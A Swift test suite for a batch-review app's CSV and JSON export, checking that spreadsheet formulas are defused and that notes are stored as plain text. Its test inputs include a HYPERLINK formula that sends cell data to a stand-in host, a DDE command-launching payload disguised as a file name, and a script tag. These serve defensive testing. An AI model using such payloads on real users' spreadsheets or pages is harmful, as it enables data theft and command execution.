import Foundation
import Testing
@testable import BatchReview

/// CSV escaping, and what the CSV and JSON exports hold.
@Suite struct BatchExportTests {
    @Test(arguments: [
        "=1+1", "+1", "-1", "@SUM(A1)", "\t=1+1", "\r=1+1", "\n=1+1", "  =1+1", "\u{200B}=1+1", "\u{FF1D}1+1",
        "=HYPERLINK(\"http://evil.example/?\"&A1)",
    ])
    func formulasAreDefused(value: String) {
        let cell = CSVWriter.cell(value)
        #expect(cell.hasPrefix("\"'"))
        #expect(cell == "\"'" + value.replacingOccurrences(of: "\"", with: "\"\"") + "\"")
    }

    @Test func ordinaryTextIsOnlyQuoted() {
        #expect(CSVWriter.cell("photo-1.jpg") == "\"photo-1.jpg\"")
        #expect(CSVWriter.cell("a=b") == "\"a=b\"")
        #expect(CSVWriter.cell("") == "\"\"")
        #expect(CSVWriter.cell("say \"hi\", then\nleave") == "\"say \"\"hi\"\", then\nleave\"")
        #expect(CSVWriter.document([["a", "b"], ["c", "d"]]) == "\"a\",\"b\"\r\n\"c\",\"d\"\r\n")
    }

    @Test func theCSVHoldsResultsAndReviews() throws {
        let photo = BatchFile.finished("=cmd|'calc'!A1.jpg", score: 87.25, fired: ["ela", "clone"], notApplicable: ["cfa"])
        var batch = try ReviewBatch.example([photo, .failed("bad.bmp", message: "@corrupt")])
        try batch.setReview(Review(status: .needsAttention, note: "+see \"here\"", at: at(0)), for: photo.id)
        let lines = batch.csv().components(separatedBy: "\r\n")
        #expect(lines.count == 4 && lines[3].isEmpty)
        #expect(lines[0] == ReviewBatch.csvHeader.map { "\"\($0)\"" }.joined(separator: ","))
        #expect(lines[1] == #""'=cmd|'calc'!A1.jpg","image","complete","87.2","example","ela; clone","cfa","","needsAttention","'+see ""here""","2023-11-14T22:13:20Z""#)
        #expect(lines[2] == #""bad.bmp","image","failed","","","","","'@corrupt","unreviewed","","""#)
    }

    @Test func theJSONKeepsTheReportAsItIsNextToTheReview() throws {
        let file = BatchFile.finished("a.jpg", score: 12)
        var batch = try ReviewBatch.example([file])
        try batch.setReview(Review(status: .cleared, note: "<script>alert(1)</script>", at: at(0)), for: file.id)
        let report = #"{"a":[1,2.5,true,null,"x"],"score":0.1}"#
        let data = try BatchExport(batch, files: batch.files, reports: [file.id: Data(report.utf8)], at: at(9)).encoded()

        let decoded = try JSONDecoder().decode(JSONValue.self, from: data)
        guard case .object(let root) = decoded, case .array(let files)? = root["files"], case .object(let entry)? = files.first else {
            Issue.record("unexpected shape")
            return
        }
        #expect(try entry["report"] == JSONDecoder().decode(JSONValue.self, from: Data(report.utf8)))
        #expect(entry["review"] == .object(["status": .string("cleared"), "note": .string("<script>alert(1)</script>"), "updatedAt": .string("2023-11-14T22:13:20Z")]))
        #expect(root["notice"] == .string(BatchExport.notice))
    }
}
